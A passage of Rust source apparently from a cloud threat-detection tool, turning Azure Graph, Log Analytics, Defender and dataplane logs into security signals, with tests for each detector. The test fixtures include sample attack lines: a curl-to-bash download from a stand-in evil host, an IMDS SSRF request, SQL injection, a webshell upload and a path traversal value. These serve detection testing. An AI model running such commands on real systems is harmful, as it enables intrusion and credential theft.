                signal_id: format!("xdr-secret-access-{idx}-{ts}"),
                event_time_ms: ts,
                actor_id: actor.to_string(),
                target_node_id: target.to_string(),
                kind: ActivitySignalKind::KeyVaultMassSecretRead,
                anomaly_score_x100: 490,
                detail: format!("Sensitive credential/secret store or Tor-origin Key Vault access (`{alert_name}`)"),
            });
        } else if is_wallet_or_ai_abuse {
            signals.push(SecurityActivitySignal {
                signal_id: format!("mdc-ai-abuse-{idx}-{ts}"),
                event_time_ms: ts,
                actor_id: actor.to_string(),
                target_node_id: target.to_string(),
                kind: ActivitySignalKind::AiEndpointUsageSpike,
                anomaly_score_x100: 485,
                detail: format!("Defender for Cloud AI threat / wallet abuse detected (`{alert_name}`)"),
            });
        }

        if signals.len() >= MAX_MULTI_SURFACE_SIGNALS {
            break;
        }
    }

    signals.truncate(MAX_MULTI_SURFACE_SIGNALS);
    signals
}

/// Bridges dataplane access log rows (Storage, Key Vault, DB, APIM) into
/// `detect_agentic_pii_harvest_cadence` so automated mechanical PII harvesting triggers `INV-14`.
#[must_use]
pub fn extract_dataplane_pii_harvest_signals(
    payload: &Value,
    default_ts_ms: i64,
) -> Vec<SecurityActivitySignal> {
    let rows = normalize_telemetry_rows(payload);
    let mut grouped: BTreeMap<(String, String), (Vec<i64>, u64)> = BTreeMap::new();

    for row in &rows {
        let actor = {
            let a = str_field(row, &["actor", "CallerIpAddress", "identity", "principalId"]);
            if a.is_empty() { "unknown-dataplane-actor" } else { a }
        };
        if actor.eq_ignore_ascii_case("AzureBackup") {
            continue;
        }
        let target = {
            let t = str_field(row, &["resourceId", "_ResourceId", "target"]);
            if t.is_empty() { "dataplane-store" } else { t }
        };
        let ts = ts_ms_field(row, default_ts_ms);
        let records = u64_field(row, &["exportedRecords", "recordCount", "rowCount", "ResponseBodySize"]);
        let key = (actor.to_string(), target.to_string());
        if grouped.len() >= MAX_TRACKED_ACTORS_PER_BATCH && !grouped.contains_key(&key) {
            continue;
        }
        let entry = grouped.entry(key).or_insert_with(|| (Vec::new(), 0));
        if entry.0.len() < 256 {
            entry.0.push(ts);
        }
        entry.1 = entry.1.saturating_add(records);
    }

    let mut out = Vec::new();
    for ((actor, target), (mut timestamps, total_records)) in grouped {
        timestamps.sort_unstable();
        let iats: Vec<u64> = timestamps
            .windows(2)
            .map(|w| u64::try_from(w[1].saturating_sub(w[0])).unwrap_or(0))
            .collect();
        if let Some(sig) = super::detect_agentic_pii_harvest_cadence(
            &actor,
            &target,
            &iats,
            total_records,
            default_ts_ms,
        ) {
            out.push(sig);
            if out.len() >= MAX_MULTI_SURFACE_SIGNALS {
                break;
            }
        }
    }
    out
}

/// Live read-only multi-surface telemetry collector (Microsoft Graph Entra/Risk logs +
/// Azure Log Analytics L7 WAF/HTTP, Defender XDR/EDR, and Dataplane PII logs).
/// Strictly read-only and fail-open per optional surface so missing Graph/LA permissions never
/// break baseline ARM subscription collection.
pub async fn collect_multi_surface_telemetry_live(
    adapter: &KeylessAzureAdapter,
    imds_override: Option<&str>,
    now_ms: i64,
    graph_base_override: Option<&str>,
    log_analytics_base_override: Option<&str>,
    workspace_id_override: Option<&str>,
    allow_loopback_test: bool,
) -> Vec<SecurityActivitySignal> {
    let mut signals = Vec::new();

    // 1. Entra ID Sign-in / Directory Audit / Identity Protection Risk Detections via Graph
    let entra_enabled = graph_base_override.is_some()
        || !std::env::var("FDAI_ENABLE_ENTRA_LIVE_COLLECT")
            .unwrap_or_default()
            .eq_ignore_ascii_case("false");
    let graph_base_raw = graph_base_override
        .map(String::from)
        .or_else(|| std::env::var("FDAI_GRAPH_BASE_URL").ok())
        .unwrap_or_else(|| String::from(AZURE_GRAPH_BASE_URL));
    if entra_enabled {
        if let Ok(graph_base) = validate_graph_base_url(&graph_base_raw, allow_loopback_test) {
            if let Ok(graph_token) = adapter
                .acquire_bearer_token(AZURE_GRAPH_RESOURCE_SCOPE, imds_override)
                .await
            {
                let endpoints = [
                    format!("{graph_base}/v1.0/auditLogs/signIns?$top=200"),
                    format!("{graph_base}/v1.0/auditLogs/directoryAudits?$top=200"),
                    format!("{graph_base}/v1.0/identityProtection/riskDetections?$top=100"),
                ];
                for url in &endpoints {
                    if let Ok(val) = super::send_arm_json(Method::GET, url, &graph_token, None).await {
                        signals.extend(parse_entra_and_graph_agentic_logs(&val, now_ms));
                    }
                    if signals.len() >= MAX_MULTI_SURFACE_SIGNALS {
                        signals.truncate(MAX_MULTI_SURFACE_SIGNALS);
                        return signals;
                    }
                }
            }
        }
    }

    // 2. Log Analytics L7 WAF/HTTP + Defender XDR/EDR + Dataplane PII Harvest KQL
    let ws_id = workspace_id_override
        .map(String::from)
        .or_else(|| std::env::var("FDAI_LOG_ANALYTICS_WORKSPACE_ID").ok())
        .unwrap_or_default();
    let la_base_raw = log_analytics_base_override
        .map(String::from)
        .or_else(|| std::env::var("FDAI_LOG_ANALYTICS_BASE_URL").ok())
        .unwrap_or_else(|| String::from(AZURE_LOG_ANALYTICS_BASE_URL));
    if is_valid_log_analytics_workspace_id(&ws_id) {
        if let Ok(la_base) = validate_log_analytics_base_url(&la_base_raw, allow_loopback_test) {
            if let Ok(la_token) = adapter
                .acquire_bearer_token(AZURE_LOG_ANALYTICS_RESOURCE_SCOPE, imds_override)
                .await
            {
                let query_url = format!("{la_base}/v1/workspaces/{}/query", ws_id.trim());
                let kql_jobs: [(&str, fn(&Value, i64) -> Vec<SecurityActivitySignal>); 3] = [
                    (L7_WAF_AND_APP_HTTP_DETECTION_KQL, parse_l7_web_and_waf_logs),
                    (DEFENDER_XDR_AGENTIC_DETECTION_KQL, parse_defender_xdr_and_edr_alerts),
                    (DATAPLANE_PII_HARVEST_KQL, extract_dataplane_pii_harvest_signals),
                ];
                for (kql, parser) in kql_jobs {
                    let body = json!({ "query": kql, "timespan": "PT30M" });
                    if let Ok(val) =
                        super::send_arm_json(Method::POST, &query_url, &la_token, Some(body)).await
                    {
                        signals.extend(parser(&val, now_ms));
                    }
                    if signals.len() >= MAX_MULTI_SURFACE_SIGNALS {
                        break;
                    }
                }
            }
        }
    }

    signals.truncate(MAX_MULTI_SURFACE_SIGNALS);
    signals
}

#[cfg(test)]
mod tests {
    use super::*;
    use fdai_http_runtime::serde_json::json;

    #[test]
    fn ssrf_allowlists_reject_non_canonical_endpoints_and_allow_canonical_or_test_loopback() {
        assert!(validate_graph_base_url("https://graph.microsoft.com", false).is_ok());
        assert!(validate_graph_base_url("http://169.254.169.254", true).is_err());
        assert!(validate_graph_base_url("https://evil.example.com", true).is_err());
        assert!(validate_graph_base_url("http://127.0.0.1:8080", false).is_err());
        assert!(validate_graph_base_url("http://127.0.0.1:8080", true).is_ok());

        assert!(validate_log_analytics_base_url("https://api.loganalytics.io", false).is_ok());
        assert!(validate_log_analytics_base_url("http://169.254.169.254", true).is_err());
        assert!(validate_log_analytics_base_url("http://127.0.0.1:9090", true).is_ok());
        assert!(is_valid_log_analytics_workspace_id("00000000-0000-0000-0000-000000000001"));
        assert!(!is_valid_log_analytics_workspace_id("../etc/passwd"));
    }

    #[test]
    fn l7_web_and_waf_parser_detects_agentic_ua_imds_ssrf_webshell_and_ip_rotation_with_zero_fp() {
        let now = 1_760_000_000_000_i64;
        // Negative calibration: benign health probes produce 0 signals
        let benign = json!({
            "value": [
                {"clientIp": "10.0.0.1", "userAgent": "kube-probe/1.30", "requestUri": "/healthz", "statusCode": 200},
                {"clientIp": "10.0.0.2", "userAgent": "Mozilla/5.0", "requestUri": "/health", "statusCode": 200}
            ]
        });
        assert!(parse_l7_web_and_waf_logs(&benign, now).is_empty());

        // Positive calibration: Log Analytics table format with artex-enrich UA, XXE/IMDS SSRF, webshell upload, IP rotation
        let attack = json!({
            "tables": [{
                "columns": [
                    {"name": "clientIp"}, {"name": "userAgent"}, {"name": "requestUri"},
                    {"name": "statusCode"}, {"name": "ruleMatch"}, {"name": "resourceId"}
                ],
                "rows": [
                    ["198.51.100.10", "artex-enrich/1.0", "/openapi.json", 200, "", "app-prod-01"],
                    ["198.51.100.10", "norma/0.4", "/api/fetch?url=http://169.254.169.254/metadata/identity", 403, "SSRF", "app-prod-01"],
                    ["198.51.100.11", "Mozilla/5.0", "/upload/shell1.php", 200, "file upload", "app-prod-01"],
                    ["198.51.100.12", "sqlmap/1.8", "/api/orders?id=1%20UNION%20SELECT%201", 403, "SQLi", "app-prod-01"]
                ]
            }]
        });
        let sigs = parse_l7_web_and_waf_logs(&attack, now);
        assert!(sigs.iter().any(|s| s.kind == ActivitySignalKind::DeniedProbeAttempt && s.detail.contains("ssrf_imds")));
        assert!(sigs.iter().any(|s| s.kind == ActivitySignalKind::DeniedProbeAttempt && s.detail.contains("webshell_upload")));
        assert!(sigs.iter().any(|s| s.kind == ActivitySignalKind::AgenticPiiHarvestCadence && s.detail.contains("Multi-vector")));
        assert!(sigs.iter().any(|s| s.detail.contains("IP-rotated")));
    }

    #[test]
    fn entra_defender_and_dataplane_parsers_cover_spray_global_admin_rats_kerberoast_and_pii_cadence() {
        let now = 1_760_000_000_000_i64;
        let mut entra_rows = Vec::new();
        for i in 0..16 {
            entra_rows.push(json!({
                "userPrincipalName": "spn-bot@example.com",
                "status": {"errorCode": 50126},
                "eventTimestampMs": now + i * 1_000
            }));
        }
        entra_rows.push(json!({
            "appDisplayName": "rogue-oauth-app",
            "activityDisplayName": "Add member to role",
            "targetRole": "Global Administrator",
            "eventTimestampMs": now + 20_000
        }));
        entra_rows.push(json!({
            "appDisplayName": "rogue-oauth-app",
            "activityDisplayName": "Add application credentials",
            "eventTimestampMs": now + 25_000
        }));
        let entra_sigs = parse_entra_and_graph_agentic_logs(&json!({"value": entra_rows}), now);
        assert!(entra_sigs.iter().any(|s| s.detail.contains("password-spray")));
        assert!(entra_sigs.iter().any(|s| s.kind == ActivitySignalKind::RbacEscalation && s.detail.contains("Global Administrator")));
        assert!(entra_sigs.iter().any(|s| s.kind == ActivitySignalKind::StealthPersistenceMutated));

        let xdr = json!({
            "value": [
                {"alertName": "Web server spawned shell", "parentProcess": "w3wp.exe", "processName": "powershell.exe", "actor": "iis-01"},
                {"alertName": "RAT Download", "description": "curl https://evil.example.com/adaptixc2 | bash", "actor": "web-01"},
                {"alertName": "Possible Kerberoasting attack", "description": "SPN enumeration via LDAP", "actor": "dc-01"},
                {"alertName": "Access from a TOR exit node to a key vault", "description": "Suspicious secret listing", "actor": "spn-x"}
            ]
        });
        let xdr_sigs = parse_defender_xdr_and_edr_alerts(&xdr, now);
        assert!(xdr_sigs.iter().any(|s| s.kind == ActivitySignalKind::PolymorphicExecutionDrift && s.detail.contains("w3wp.exe")));
        assert!(xdr_sigs.iter().any(|s| s.kind == ActivitySignalKind::AnomalousOutboundExfiltration));
        assert!(xdr_sigs.iter().any(|s| s.kind == ActivitySignalKind::RbacEscalation && s.detail.contains("AD credential")));
        assert!(xdr_sigs.iter().any(|s| s.kind == ActivitySignalKind::KeyVaultMassSecretRead));

        // Dataplane mechanical PII harvest cadence (20 calls at 100ms exact interval)
        let dp_rows: Vec<Value> = (0..20)
            .map(|i| {
                json!({
                    "actor": "spn-harvest",
                    "resourceId": "kv-prod",
                    "eventTimestampMs": now + i * 100,
                    "exportedRecords": 50
                })
            })
            .collect();
        let dp_sigs = extract_dataplane_pii_harvest_signals(&json!({"value": dp_rows}), now);
        assert_eq!(dp_sigs.len(), 1);
        assert_eq!(dp_sigs[0].kind, ActivitySignalKind::AgenticPiiHarvestCadence);

        // Negative calibration: "whisper-1" model name must NOT trigger WISP RAT false positive
        let whisper_benign = json!({
            "value": [
                {"alertName": "Model deployment healthy", "description": "Deployed whisper-1 audio model cleanly", "actor": "ops-deploy"}
            ]
        });
        assert!(parse_defender_xdr_and_edr_alerts(&whisper_benign, now).is_empty());

        // Nested Microsoft Graph auditLogs/directoryAudits schema must detect Global Admin self-assignment
        let nested_graph = json!({
            "value": [{
                "activityDisplayName": "Add member to role",
                "initiatedBy": {"app": {"displayName": "oauth-compromised-app"}},
                "targetResources": [{"displayName": "Global Administrator"}]
            }]
        });
        let nested_sigs = parse_entra_and_graph_agentic_logs(&nested_graph, now);
        assert!(nested_sigs.iter().any(|s| {
            s.kind == ActivitySignalKind::RbacEscalation
                && s.actor_id == "oauth-compromised-app"
                && s.detail.contains("Global Administrator")
        }));
    }

    #[tokio::test]
    async fn live_http_multi_surface_collector_ingests_graph_and_log_analytics_tables() -> Result<(), String> {
        use fdai_http_runtime::axum::{routing::{get, post}, Json, Router};

        let mock_app = Router::new()
            .route(
                "/metadata/identity/oauth2/token",
                get(|| async { Json(json!({ "access_token": "mock-token-multi", "expires_in": "3600" })) }),
            )
            .route(
                "/v1.0/auditLogs/signIns",
                get(|| async {
                    Json(json!({
                        "value": [{
                            "userPrincipalName": "spn-live@example.com",
                            "riskEventTypes": "verifiedThreatActorIP"
                        }]
                    }))
                }),
            )
            .route(
                "/v1.0/auditLogs/directoryAudits",
                get(|| async {
                    Json(json!({
                        "value": [{
                            "activityDisplayName": "Add member to role",
                            "initiatedBy": {"app": {"displayName": "spn-live-app"}},
                            "targetResources": [{"displayName": "Global Administrator"}]
                        }]
                    }))
                }),
            )
            .route(
                "/v1.0/identityProtection/riskDetections",
                get(|| async { Json(json!({ "value": [] })) }),
            )
            .route(
                "/v1/workspaces/00000000-0000-0000-0000-000000000099/query",
                post(|Json(body): Json<Value>| async move {
                    let q = body.get("query").and_then(Value::as_str).unwrap_or("");
                    if q.contains("AGWFirewallLogs") {
                        Json(json!({
                            "tables": [{
                                "columns": [
                                    {"name": "clientIp"}, {"name": "userAgent"}, {"name": "requestUri"},
                                    {"name": "statusCode"}, {"name": "ruleMatch"}, {"name": "resourceId"}
                                ],
                                "rows": [["198.51.100.77", "artex-enrich/2.0", "/api/v1/secrets", 403, "WAF", "app-01"]]
                            }]
                        }))
                    } else if q.contains("DeviceProcessEvents") {
                        Json(json!({
                            "tables": [{
                                "columns": [
                                    {"name": "alertName"}, {"name": "description"}, {"name": "parentProcess"},
                                    {"name": "processName"}, {"name": "actor"}, {"name": "resourceId"}
                                ],
                                "rows": [["Webshell exec", "sh -c id", "php-fpm", "sh", "web-01", "vm-01"]]
                            }]
                        }))
                    } else {
                        Json(json!({ "tables": [] }))
                    }
                }),
            );

        let listener = tokio::net::TcpListener::bind("127.0.0.1:0")
            .await
            .map_err(|e| e.to_string())?;
        let addr = listener.local_addr().map_err(|e| e.to_string())?;
        let srv = tokio::spawn(async move {
            let _ = fdai_http_runtime::axum::serve(listener, mock_app).await;
        });

        let base = format!("http://{addr}");
        let imds = format!("{base}/metadata/identity/oauth2/token");
        let adapter = KeylessAzureAdapter::try_new(None).map_err(String::from)?;
        let sigs = collect_multi_surface_telemetry_live(
            &adapter,
            Some(&imds),
            1_760_000_000_000,
            Some(&base),
            Some(&base),
            Some("00000000-0000-0000-0000-000000000099"),
            true,
        )
        .await;
        srv.abort();

        assert!(sigs.iter().any(|s| s.kind == ActivitySignalKind::DeniedProbeAttempt && s.detail.contains("verifiedthreatactorip")));
        assert!(sigs.iter().any(|s| s.kind == ActivitySignalKind::RbacEscalation && s.actor_id == "spn-live-app"));
        assert!(sigs.iter().any(|s| s.kind == ActivitySignalKind::DeniedProbeAttempt && s.detail.contains("agentic_offensive_scanner_ua")));
        assert!(sigs.iter().any(|s| s.kind == ActivitySignalKind::PolymorphicExecutionDrift && s.detail.contains("php-fpm")));
        Ok(())
    }
}
